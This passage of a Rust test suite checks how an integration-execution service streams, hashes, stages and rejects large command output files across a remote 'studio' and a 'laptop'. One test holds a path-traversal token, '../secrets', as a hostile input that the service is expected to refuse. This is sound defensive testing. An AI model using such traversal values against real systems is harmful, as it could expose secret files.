    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": ["dist"] })).await;
    let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
    assert_eq!((result.error.as_deref(), asked), (Some("the studio runs a pill.dev from before integration input files: update pill.dev on that machine, then retry"), 0));
    studio_never_asked(&mut w).await;
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    w.studio_runs_for(&call, "").await;
    assert_eq!(w.result(&call).await.error, None);
    let _ = (&w.hub, &w.laptop_id);
}

/// Step 4 (Review 1 P2-1, P2-2): once the program ran, an `output_file`
/// that cannot be written is said with how the run ended, never as if it
/// never ran. The file changed while it ran (`Conflict`): its stage is
/// dropped. A newer lease wrote it (`StaleLease`): the node dropped the
/// stage itself, so nothing more is asked of it. The thread made a reader
/// while it ran: the stage is dropped and nothing committed.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_output_file_not_written_after_its_run_says_how_the_run_ended() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];
    let mut w = World::open_in_project("integrations-output-file-after", &features, Runs::LaptopSaves, false).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let any = |_: &IntegrationOrder| true;

    // The file changed while it ran: the stage dropped, the run's end said.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin" })).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    studio_gives_bytes(&mut w, any, b"\x00\x01bytes", 4).await;
    let served = laptop_serves(&mut w, Commit::Conflict).await;
    assert!(served.commit.is_some() && served.aborted, "committed over a changed file: refused, its stage dropped");
    let why = w.result(&call).await.error.expect("not written");
    assert!(why.starts_with("gh ran (exit 4) but `output_file` was not written: ") && why.contains("changed while the program ran"), "{why}");

    // A newer lease wrote it: the node dropped the stage; nothing more asked.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "43"], "output_file": "out/b.bin" })).await;
    laptop_stats(&mut w, "/work/runner/out/b.bin", None).await;
    studio_gives_bytes(&mut w, any, b"stale", 0).await;
    let served = laptop_serves(&mut w, Commit::Stale).await;
    assert!(served.commit.is_some() && !served.aborted);
    let why = w.result(&call).await.error.expect("not written");
    assert!(why.starts_with("gh ran (exit 0) but `output_file` was not written: ") && why.contains("another save"), "{why}");
    // Read after its result, which it would pass over: no drop followed.
    laptop_saves_nothing_more(&mut w).await;

    // Made a reader while it ran: staged, then dropped, never committed.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "44"], "output_file": "out/c.bin" })).await;
    laptop_stats(&mut w, "/work/runner/out/c.bin", None).await;
    let role = w.project.as_ref().map(|(_, hive)| hive.clone()).expect("its role");
    w.client.done("role.update", json!({ "role": role, "reads_only": true }));
    studio_gives_bytes(&mut w, any, b"late", 9).await;
    let served = laptop_serves(&mut w, Commit::Committed).await;
    assert!(served.commit.is_none() && served.aborted && served.chunks == 1, "staged, dropped, never committed");
    let why = w.result(&call).await.error.expect("not written");
    assert!(why.starts_with("gh ran (exit 9) but `output_file` was not written: ") && why.contains("only reads"), "{why}");
    let _ = (&w.hub, &w.laptop_id);
}

/// The token the studio keeps a large output under.
const KEPT_TOKEN: &str = "00112233445566778899aabbccddeeff";

/// The studio's next order, a run for a file, answered as one whose output
/// it keeps: `spool` as it says it, beside `inline` where given.
async fn studio_keeps(w: &mut World, spool: pill_proto::integrations_exec::OutputSpool, inline: Option<&str>) -> IntegrationOrder {
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { raw_stdout: true, .. }), "{:?}", order.op);
    let ran = IntegrationRunOutput { exit_code: Some(0), stdout_base64: inline.map(str::to_owned), stdout_spool: Some(spool), stderr: "said\n".into(), duration_ms: 7, ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    order
}

/// The studio gives back `bytes` a piece at a time, each read as `cut`
/// leaves it, until the hub has it let go of them: with the last piece
/// where `whole`, else by an order of its own. What it was asked for, as
/// (offset, length, release).
async fn studio_streams(studio: &mut StandIn, bytes: &[u8], whole: bool, cut: impl Fn(u64, Vec<u8>) -> Vec<u8>) -> Vec<(u64, u64, bool)> {
    use base64::Engine as _;
    let mut asked = Vec::new();
    loop {
        let order = tokio::time::timeout(QUICK, studio.until("a piece asked for", order_of)).await.expect("the studio is asked");
        let IntegrationOp::ReadOutputPiece { token, offset, length, release } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!(token, KEPT_TOKEN);
        asked.push((*offset, *length, *release));
        let let_go = *release && *length == 0;
        let piece = if let_go { Vec::new() } else { cut(*offset, bytes[*offset as usize..(*offset + *length) as usize].to_vec()) };
        let size = if let_go { 0 } else { bytes.len() as u64 };
        let result = IntegrationResult::OutputPiece { offset: *offset, size, base64: base64::engine::general_purpose::STANDARD.encode(piece) };
        studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        if let_go || (whole && *release) {
            return asked;
        }
    }
}

fn sha256_of(bytes: &[u8]) -> String {
    use sha2::Digest as _;
    sha2::Sha256::digest(bytes).iter().map(|b| format!("{b:02x}")).collect()
}

fn streaming_features() -> [&'static str; 6] {
    use pill_proto::integrations_exec::{INTEGRATION_EXEC_OUTPUT_FILE_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_STREAM_FEATURE};
    [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_STREAM_FEATURE]
}

/// `itm_01MAR51101N9H278CDNZ8XX8B2`: an output past 8 MiB (75 s of 48 kHz
/// PCM as base64, in JSON) is asked for whole, up to 64 MiB, read from the
/// studio 1 MiB at a time and staged so on the laptop, let go of with its
/// last piece, and said back by its path, size and hash: never its bytes
/// nor its token. One no larger than an answer holds still comes in it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_file_is_streamed_whole_and_never_inline() {
    use base64::Engine as _;
    use pill_proto::integrations_exec::OutputSpool;
    let mut w = World::open("integrations-output-file-stream", &streaming_features(), Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();

    let pcm: Vec<u8> = (0..75 * 96_000u32).map(|n| (n.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
    let bytes = json!({ "audio_base64": base64::engine::general_purpose::STANDARD.encode(&pcm), "alignment": { "characters": ["h", "i"], "character_start_times_seconds": [0.0, 74.9] } }).to_string().into_bytes();
    assert!(bytes.len() > 9 * 1024 * 1024, "past what one answer holds");
    let sha = sha256_of(&bytes);
    let resolved = "/work/runner/out/guide.json";
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/guide.json" })).await;
    laptop_stats(&mut w, resolved, None).await;
    let order = studio_keeps(&mut w, OutputSpool { token: KEPT_TOKEN.into(), bytes: bytes.len() as u64, sha256: sha.clone() }, None).await;
    assert!(matches!(&order.op, IntegrationOp::Exec { max_output_bytes, .. } if *max_output_bytes == 64 * 1024 * 1024), "{:?}", order.op);
    let (asked, served) = tokio::join!(studio_streams(&mut w.studio, &bytes, true, |_, piece| piece), stand_in_saves(&mut w.laptop, &w.thread, Commit::Committed, None));
    let whole = bytes.len() as u64;
    let want: Vec<(u64, u64, bool)> = (0..whole.div_ceil(1 << 20)).map(|n| (n << 20, (whole - (n << 20)).min(1 << 20), (n + 1) << 20 >= whole)).collect();
    assert_eq!(asked, want, "each piece once, in turn, let go of with the last alone");
    assert!(served.kept == bytes, "every byte, as given");
    assert_eq!(served.chunks, want.len());
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!(answer, json!({ "integration": "github", "profile": "work", "exit_code": 0, "output_file": resolved, "bytes": bytes.len(), "sha256": sha, "stderr": "said\n", "truncated": false, "duration_ms": 7 }));
    for said in [serde_json::to_string(&w.client.events()).unwrap(), w.hub.log_text()] {
        assert!(!said.contains(KEPT_TOKEN), "its token is never said");
    }

    // Asked for more than 8 MiB by name: that much; and one an answer
    // holds comes in it, with nothing more asked of the studio.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "43"], "output_file": "out/small.bin", "output_kb": 16_384 })).await;
    laptop_stats(&mut w, "/work/runner/out/small.bin", None).await;
    let order = studio_gives_bytes(&mut w, |_| true, b"\x00small", 0).await;
    assert!(matches!(&order.op, IntegrationOp::Exec { max_output_bytes, .. } if *max_output_bytes == 16 * 1024 * 1024), "{:?}", order.op);
    assert_eq!(laptop_saves(&mut w).await.0, b"\x00small");
    assert_eq!(w.result(&call).await.error, None);
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// A studio that gives back bytes but none past its answer runs as before
/// with 8 MiB; asked for more by name, it is told to update, before the
/// file is looked at or anything runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_file_is_refused_before_anything_runs_on_a_studio_from_before() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    let older = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];
    let mut w = World::open("integrations-output-file-stream-older", &older, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin", "output_kb": 16_384 })).await;
    assert!(why.contains("from before large integration output files (over 8 MiB)"), "{why}");
    laptop_saves_nothing_more(&mut w).await;
    studio_never_asked(&mut w).await;
    for args in [json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" }), json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin", "output_kb": 8_192 })] {
        let call = w.call(EXEC_TOOL, args).await;
        laptop_stats(&mut w, "/work/runner/out.bin", None).await;
        let order = studio_gives_bytes(&mut w, |_| true, b"ok", 0).await;
        assert!(matches!(&order.op, IntegrationOp::Exec { max_output_bytes, .. } if *max_output_bytes == 8 * 1024 * 1024), "{:?}", order.op);
        assert_eq!(laptop_saves(&mut w).await.0, b"ok");
        assert_eq!(w.result(&call).await.error, None);
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// A large output that cannot be written whole is written not at all: its
/// stage is dropped on the laptop, the studio is told to let go of it, and
/// the caller how the run ended. Its hash another's, a piece cut short, the
/// laptop full, the file changed meanwhile, or a studio that says what
/// cannot be so (nothing then read or staged).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_file_not_whole_is_dropped_on_both_machines() {
    use pill_proto::integrations_exec::OutputSpool;
    let mut w = World::open("integrations-output-file-stream-fails", &streaming_features(), Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let bytes: Vec<u8> = (0..(2 * 1024 * 1024 + 99u32)).map(|n| (n.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
    let args = json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin", "output_kb": 9_216 });
    let good = OutputSpool { token: KEPT_TOKEN.into(), bytes: bytes.len() as u64, sha256: sha256_of(&bytes) };
    let let_go = (0, 0, true);
    let unwritten = |why: Option<String>, said: &str| {
        let why = why.expect("not written");
        assert!(why.starts_with("gh ran (exit 0) but `output_file` was not written: ") && why.contains(said) && !why.contains(KEPT_TOKEN), "{why}");
    };

    // (its hash, a piece cut short, chunks the laptop takes, pieces read, what is said)
    let another = "ab".repeat(32);
    for (sha, short, full_after, read, said) in [(another.as_str(), false, None, 3, "not the one the machine kept"), (good.sha256.as_str(), true, None, 2, "only part"), (good.sha256.as_str(), false, Some(1), 2, "no space left on the laptop")] {
        let call = w.call(EXEC_TOOL, args.clone()).await;
        laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
        studio_keeps(&mut w, OutputSpool { sha256: sha.into(), ..good.clone() }, None).await;
        let cut = |offset: u64, mut piece: Vec<u8>| {
            if short && offset > 0 {
                piece.pop();
            }
            piece
        };
        let (asked, served) = tokio::join!(studio_streams(&mut w.studio, &bytes, false, cut), stand_in_saves(&mut w.laptop, &w.thread, Commit::Committed, full_after));
        assert_eq!((asked.len(), asked.last()), (read + 1, Some(&let_go)), "{said}: {asked:?}");
        assert!(served.aborted && served.commit.is_none(), "{said}");
        assert!(served.chunks < 3, "{said}: its last piece is never staged");
        unwritten(w.result(&call).await.error, said);
    }

    // More than a piece holds, refused by its length: never decoded.
    let call = w.call(EXEC_TOOL, args.clone()).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    studio_keeps(&mut w, good.clone(), None).await;
    let asked = studio_streams(&mut w.studio, &bytes, false, |_, mut piece| {
        piece.extend([0; 3]);
        piece
    })
    .await;
    assert_eq!(asked, [(0, 1 << 20, false), let_go]);
    unwritten(w.result(&call).await.error, "more than was asked");

    // The file changed while it ran: read whole and let go of already, its
    // stage alone dropped.
    let call = w.call(EXEC_TOOL, args.clone()).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    studio_keeps(&mut w, good.clone(), None).await;
    let (asked, served) = tokio::join!(studio_streams(&mut w.studio, &bytes, true, |_, piece| piece), stand_in_saves(&mut w.laptop, &w.thread, Commit::Conflict, None));
    assert!(asked.len() == 3 && served.commit.is_some() && served.aborted);
    unwritten(w.result(&call).await.error, "changed while the program ran");

    // What the studio says cannot be so: more than was asked for, nothing,
    // no hash, or its output twice over. Let go of, none of it read.
    for (spool, inline, said) in [
        (OutputSpool { bytes: 9 * 1024 * 1024 + 1, ..good.clone() }, None, "more than"),
        (OutputSpool { bytes: 0, ..good.clone() }, None, "nothing that can be read"),
        (OutputSpool { sha256: good.sha256.to_uppercase(), ..good.clone() }, None, "nothing that can be read"),
        (good.clone(), Some("AP8="), "twice over"),
    ] {
        let call = w.call(EXEC_TOOL, args.clone()).await;
        laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
        studio_keeps(&mut w, spool, inline).await;
        assert_eq!(studio_streams(&mut w.studio, &bytes, false, |_, piece| piece).await, [let_go], "{said}");
        unwritten(w.result(&call).await.error, said);
        laptop_saves_nothing_more(&mut w).await;
    }
    // A name that is no token is never sent back.
    let call = w.call(EXEC_TOOL, args.clone()).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    studio_keeps(&mut w, OutputSpool { token: "../secrets".into(), ..good }, None).await;
    unwritten(w.result(&call).await.error, "nothing that can be read");
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// A studio whose connection drops part way through a large output is asked
/// for that piece once more when it is back, and the file lands whole. One
/// that drops on the same piece again costs the output: the laptop's stage
/// is dropped, and the caller told how the run ended.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_file_outlives_one_dropped_connection() {
    use base64::Engine as _;
    use pill_proto::integrations_exec::OutputSpool;
    let features = streaming_features();
    let mut w = World::open("integrations-output-file-stream-drop", &features, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let bytes: Vec<u8> = (0..(3 * 1024 * 1024 + 99u32)).map(|n| (n.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
    let spool = OutputSpool { token: KEPT_TOKEN.into(), bytes: bytes.len() as u64, sha256: sha256_of(&bytes) };
    let (address, id, key) = (w.hub.address(), w.studio_id.clone(), w.studio_key.clone());
    for drops in [1, 2] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin" })).await;
        laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
        studio_keeps(&mut w, spool.clone(), None).await;
        let World { studio, laptop, thread, .. } = &mut w;
        let streams = async {
            let (mut asked, mut dropped) = (Vec::new(), 0);
            loop {
                let order = tokio::time::timeout(QUICK, studio.until("a piece asked for", order_of)).await.expect("the studio is asked");
                let IntegrationOp::ReadOutputPiece { offset, length, release, .. } = order.op else { panic!("{:?}", order.op) };
                asked.push((offset >> 20, release));
                // Gone before it answers the second piece.
                if offset == 1 << 20 && dropped < drops {
                    dropped += 1;
                    let back = World::studio_dials(&address, &id, &key, &features).await;
                    std::mem::replace(studio, back).close().await;
                    if dropped == 2 {
                        return asked;
                    }
                    continue;
                }
                let piece = &bytes[offset as usize..(offset + length) as usize];
                let result = IntegrationResult::OutputPiece { offset, size: bytes.len() as u64, base64: base64::engine::general_purpose::STANDARD.encode(piece) };
                studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
                if release {
                    return asked;
                }
            }
        };
        let (asked, served) = tokio::join!(streams, stand_in_saves(laptop, thread, Commit::Committed, None));
        if drops == 1 {
            assert_eq!(asked, [(0, false), (1, false), (1, false), (2, false), (3, true)], "that piece alone, once more");
            assert!(served.kept == bytes && served.commit.is_some() && !served.aborted);
            let result = w.result(&call).await;
            assert_eq!(result.error, None, "{result:?}");
            let answer: Value = serde_json::from_str(&result.content).unwrap();
            assert_eq!((answer["bytes"].as_u64(), answer["sha256"].as_str()), (Some(bytes.len() as u64), Some(spool.sha256.as_str())), "{answer}");
        } else {
            assert_eq!(asked, [(0, false), (1, false), (1, false)], "never a third time");
            assert!(served.aborted && served.commit.is_none() && served.chunks == 1);
            let why = w.result(&call).await.error.expect("not written");
            assert!(why.starts_with("gh ran (exit 0) but `output_file` was not written: "), "{why}");
        }
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// A studio away as the last piece comes up is waited for: nothing is let go
/// of until that piece is asked for, so it is asked for once it is back, once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_files_last_piece_waits_for_its_machine_to_be_back() {
    use pill_proto::integrations_exec::OutputSpool;
    let features = streaming_features();
    let mut w = World::open("integrations-output-file-stream-last", &features, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let bytes: Vec<u8> = (0..(1024 * 1024 + 99u32)).map(|n| (n.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
    let (address, id, key) = (w.hub.address(), w.studio_id.clone(), w.studio_key.clone());
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin" })).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    studio_keeps(&mut w, OutputSpool { token: KEPT_TOKEN.into(), bytes: bytes.len() as u64, sha256: sha256_of(&bytes) }, None).await;
    let World { studio, laptop, thread, .. } = &mut w;
    let (gone, away) = tokio::sync::oneshot::channel();
    let streams = async {
        use base64::Engine as _;
        let order = tokio::time::timeout(QUICK, studio.until("the first piece asked for", order_of)).await.expect("the studio is asked");
        let IntegrationOp::ReadOutputPiece { offset: 0, length, release: false, .. } = order.op else { panic!("{:?}", order.op) };
        let result = IntegrationResult::OutputPiece { offset: 0, size: bytes.len() as u64, base64: base64::engine::general_purpose::STANDARD.encode(&bytes[..length as usize]) };
        studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        // Gone before the laptop has kept that piece, so before the last is
        // asked for; back a while after it would have been.
        studio.hang_up().await;
        tokio::time::sleep(Duration::from_millis(500)).await;
        gone.send(()).unwrap();
        tokio::time::sleep(Duration::from_millis(1_500)).await;
        *studio = World::studio_dials(&address, &id, &key, &features).await;
        studio_streams(studio, &bytes, true, |_, piece| piece).await
    };
    let saves = async {
        away.await.unwrap();
        stand_in_saves(laptop, thread, Commit::Committed, None).await
    };
    let (asked, served) = tokio::join!(streams, saves);
    assert_eq!(asked, [(1 << 20, 99, true)], "asked for once, when it is back");
    assert!(served.kept == bytes && served.commit.is_some() && !served.aborted);
    assert_eq!(w.result(&call).await.error, None);
    let _ = (&w.hub, &w.laptop_id);
}

/// A studio that restarts or stops before a large output is read back says
/// its read never ran: the caller is told the output is lost and the command
/// ran, never that it did not, which would have it run again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_lost_to_a_restart_is_never_said_to_be_a_run_that_never_was() {
    use pill_proto::integrations_exec::{restarting_reason, stopping_reason, OutputSpool};
    let mut w = World::open("integrations-output-file-restart", &streaming_features(), Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    // One piece, asked for once; or more, the first asked for once more.
    for (bytes, asks) in [(99, 1), ((1 << 20) + 99, 2)] {
        for reason in [restarting_reason("0.2.0"), stopping_reason("told by a signal")] {
            let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin" })).await;
            laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
            studio_keeps(&mut w, OutputSpool { token: KEPT_TOKEN.into(), bytes, sha256: "ab".repeat(32) }, None).await;
            for ask in 0..=asks {
                let order = w.studio_answers(IntegrationResult::Refused { reason: reason.clone() }).await;
                let IntegrationOp::ReadOutputPiece { offset: 0, length, release, .. } = order.op else { panic!("{:?}", order.op) };
                assert_eq!(length == 0 && release, ask == asks, "its reads, then let go of");
            }
            let why = w.result(&call).await.error.expect("not written");
            assert_eq!(why, "gh ran (exit 0) but `output_file` was not written: its machine restarted or stopped before the rest of its output could be read. The command itself did run: check what it did before running it again", "{reason}");
            laptop_saves_nothing_more(&mut w).await;
        }
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// A run whose large output its machine could not keep ran all the same:
/// said with how it ended and why, nothing staged, nothing asked for again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_large_output_its_machine_lost_is_said_with_how_the_run_ended() {
    let mut w = World::open("integrations-output-file-lost", &streaming_features(), Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/a.bin" })).await;
    laptop_stats(&mut w, "/work/runner/out/a.bin", None).await;
    let lost = IntegrationRunOutput { exit_code: Some(3), stdout_spool_error: Some("the disk is full".into()), ..IntegrationRunOutput::default() };
    w.studio_answers(IntegrationResult::Ran(lost)).await;
    let why = w.result(&call).await.error.expect("not written");
    assert_eq!(why, "gh ran (exit 3) but `output_file` was not written: its output was not kept on the machine it ran on: the disk is full");
    laptop_saves_nothing_more(&mut w).await;
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// Review 1 P2-2: a thread whose role only reads writes no `output_file`:
/// refused before its file is read or anything runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_reader_writes_no_output_file_and_nothing_runs() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];
    let mut w = World::open_in_project("integrations-output-file-reader", &features, Runs::LaptopSaves, true).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "diff", "7"], "output_file": "out/diff.patch" })).await;
    let result = w.result(&call).await;
    assert!(result.error.is_some(), "a reader writes none: {}", result.content);
    laptop_saves_nothing_more(&mut w).await;
    studio_never_asked(&mut w).await;
}

/// Review 1 P2-1: what follows a run reads its output as text when it went
/// to a file (Stripe Link's spend request kept as an outward action and an
/// Inbox ask), and still runs when the file could not be written.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn what_follows_a_run_reads_its_output_file_and_runs_though_it_was_not_written() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];
    let mut w = World::open("integrations-output-file-hooks", &features, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Personal", "slug": "personal", "provider": "payments", "capability_tier": "admin" }));
    // Signed in, as a check that passed would (itm_01MA7KBN3MNKNZXSTJW38FBPSA).
    w.hub.signed_in(&signed);
    w.grant("stripe-link", "standard");
    let create = |merchant: &str| json!(["spend-request", "create", "--merchant-name", merchant, "--merchant-url", "https://shop.example.com", "--amount", "2500", "--currency", "usd", "--context", "Order 42", "--format", "json"]);
    let printed = |id: &str| json!([{ "id": id, "status": "pending_approval", "merchant_name": "Example Shop", "amount": 2500, "currency": "usd", "approval_url": format!("https://app.link.com/approve/{id}"), "context": "Order 42" }]).to_string();
    let creates = |o: &IntegrationOrder| matches!(&o.op, IntegrationOp::Exec { run, .. } if run.argv.iter().any(|a| a == "create"));

    // Written: followed as an inline run is.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "args": create("Example Shop"), "output_file": "out/spend.json" })).await;
    laptop_stats(&mut w, "/work/runner/out/spend.json", None).await;
    studio_gives_bytes(&mut w, creates, printed("lsrq_777").as_bytes(), 0).await;
    let (kept, _, _) = laptop_saves(&mut w).await;
    assert_eq!(kept, printed("lsrq_777").into_bytes());
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    let ran: Value = serde_json::from_str(&result.content).unwrap();
    assert!(ran["pill_outward_id"].as_str().is_some() && ran["pill_ask_id"].as_str().is_some(), "followed from the file's bytes: {ran}");
    assert!(ran.get("stdout").is_none(), "{ran}");

    // Not written (the file changed): still followed, and said with its end.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "args": create("Other Shop"), "output_file": "out/spend2.json" })).await;
    laptop_stats(&mut w, "/work/runner/out/spend2.json", None).await;
    studio_gives_bytes(&mut w, creates, printed("lsrq_778").as_bytes(), 0).await;
    let served = laptop_serves(&mut w, Commit::Conflict).await;
    assert!(served.aborted);
    let why = w.result(&call).await.error.expect("not written");
    assert!(why.contains("ran (exit 0) but `output_file` was not written"), "{why}");
    let asks = w.client.get("rows", json!({ "kind": "ask" }));
    assert!(asks.to_string().contains("lsrq_778"), "the spend request is still followed: {asks}");
    let _ = (&w.hub, &w.laptop_id);
}

/// itm_01MA5VXVKJ0332P5SZC2KDMVZJ: with the whole built-in catalog (far more
/// than [`CATALOG_MOST`]), `integration_catalog` lists what the thread may
/// use first, then what is connected but not usable from here, then the
/// rest, each by id, before it is cut: GitHub, Vercel and Docker, all past
/// the first [`CATALOG_MOST`] by id, are never dropped behind unconnected
/// ones, and `usable_only` lists the usable two alone.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_whole_catalog_lists_what_a_thread_may_use_and_what_is_connected_before_the_rest() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open_with("integrations-proxy-catalog-priority", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.stop();
        hub.start_again();
    })
    .await;
    let bundled = Catalog::load(&plugins());
    // The held-back built-ins are listed to no agent, nor a staged one where
    // the hub does not offer it: this one, told nothing, offers them all.
    let ids: Vec<&str> = bundled.iter().map(|e| e.id.as_str()).filter(|id| !withheld_on_stable(id)).collect();
    assert_eq!(ids.len(), bundled.len() - HIDDEN_BUILT_IN_INTEGRATIONS.len());
    assert!(STAGED_BUILT_IN_INTEGRATIONS.iter().all(|(id, _)| ids.contains(id)), "{ids:?}");
    let past_the_cut = |id: &str| ids.iter().position(|i| *i == id).is_some_and(|at| at >= CATALOG_MOST);
    assert!(["docker", "github", "vercel"].into_iter().all(past_the_cut), "each sorts past the first {CATALOG_MOST}: {ids:?}");

    let studio = w.studio_id.clone();
    w.connect("github", &studio, None, "standard");
    w.connect("vercel", &studio, None, "standard");
    // Connected and given, but its owner turned other machines off: not
    // usable from the laptop, still listed so the thread may ask.
    let docker = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": studio }));
    w.grant("docker", "standard");
    w.client.done("integration.update", json!({ "connection": docker, "proxy_allowed": false }));

    let listed = w.answered("integration_catalog", json!({})).await;
    let shown = listed["integrations"].as_array().unwrap_or_else(|| panic!("{listed}"));
